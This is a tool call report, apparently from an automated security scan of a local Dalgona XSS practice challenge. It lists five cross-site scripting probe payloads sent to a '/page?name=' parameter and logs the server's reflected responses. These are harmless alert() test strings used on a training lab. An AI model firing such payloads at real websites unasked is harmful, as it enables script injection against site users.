# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1
- **Identifier**: page_name_xss_test
- **Call ID**: 3ETPYlcNeNyXOsmrvdiXNBz31bM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32829
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 8192
method: GET
paths: |-
    /page?name=<script>alert('XSS')</script>
    /page?name=<img src=x onerror=alert('XSS')>
    /page?name=<svg/onload=alert('XSS')>
    /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E
    /page?name=<body onload=alert('XSS')>
redirect-times: 3
regexp-match: alert\(['"]XSS['"]\)|<script|onerror=|onload=
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /page?name=<body onload=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [2/5] /page?name=<img src=x onerror=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [4/5] /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E -> Status: 200, Size: 1024 bytes
[info] [3/5] /page?name=<svg/onload=alert('XSS')> -> Status: 200, Size: 1020 bytes
[info] [1/5] /page?name=<script>alert('XSS')</script> -> Status: 200, Size: 1024 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #5: Found regexp 'alert\(['"]XSS['"]\)|<script|onerror=|onload=' in response
[info] Request #5: Found regexp 'alert\(['"]XSS['"]\)|<script|onerror=|onload=' in response
[info] Request #2: Found regexp 'alert\(['"]XSS['"]\)|<script|onerror=|onload=' in response
[info] Request #2: Found regexp 'alert\(['"]XSS['"]\)|<script|onerror=|onload=' in response
[info] Request #4: Found regexp 'alert\(['"]XSS['"]\)|<script|onerror=|onload=' in response
[info] Request #3: Found regexp 'alert\(['"]XSS['"]\)|<script|onerror=|onload=' in response
[info] Request #1: Found regexp 'alert\(['"]XSS['"]\)|<script|onerror=|onload=' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-9692962.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=<body onload=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Regexp Match [alert\(['"]XSS['"]\)|<script|onerror=|onload=]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
                                                                 ^~~~~~~~                           
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


Regexp Match [alert\(['"]XSS['"]\)|<script|onerror=|onload=]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
                                                                        ^~~~~~~~~~~~~               
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #2 ---
Path: /page?name=<img src=x onerror=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Regexp Match [alert\(['"]XSS['"]\)|<script|onerror=|onload=]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
                                                                      ^~~~~~~~~                           
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


Regexp Match [alert\(['"]XSS['"]\)|<script|onerror=|onload=]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
                                                                              ^~~~~~~~~~~~~               
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #4 ---
Path: /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E
Status: 200
Size: 1024 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:53:57 GMT
Content-Length: 1024


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss10.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="<script>alert()</script>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [alert\(['"]XSS['"]\)|<script|onerror=|onload=]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="<script>alert()</script>">
                                                                                               ^~~~~~~~                 
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #3 ---
Path: /page?name=<svg/onload=alert('XSS')>
Status: 200
Size: 1020 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:53:57 GMT
Content-Length: 1020


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss10.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="<svg/onload=alert()>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [alert\(['"]XSS['"]\)|<script|onerror=|onload=]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="<svg/onload=alert()>">
                                                                                                    ^~~~~~~~        
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #1 ---
Path: /page?name=<script>alert('XSS')</script>
Status: 200
Size: 1024 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:53:57 GMT
Content-Length: 1024


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss10.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="<script>alert()</script>">
                </form>
            </div>
        </div>
    </html>


Regexp Match [alert\(['"]XSS['"]\)|<script|onerror=|onload=]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="<script>alert()</script>">
                                                                                               ^~~~~~~~                 
  24 |                 </form>
  25 |             </div>
  26 |         </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=<body onload=alert('XSS')>              0        0         
[info] 2      /page?name=<img src=x onerror=alert('XSS')>        0        0         
[info] 4      /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E   200      1024      
[info] 3      /page?name=<svg/onload=alert('XSS')>               200      1020      
[info] 1      /page?name=<script>alert('XSS')</script>           200      1024      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
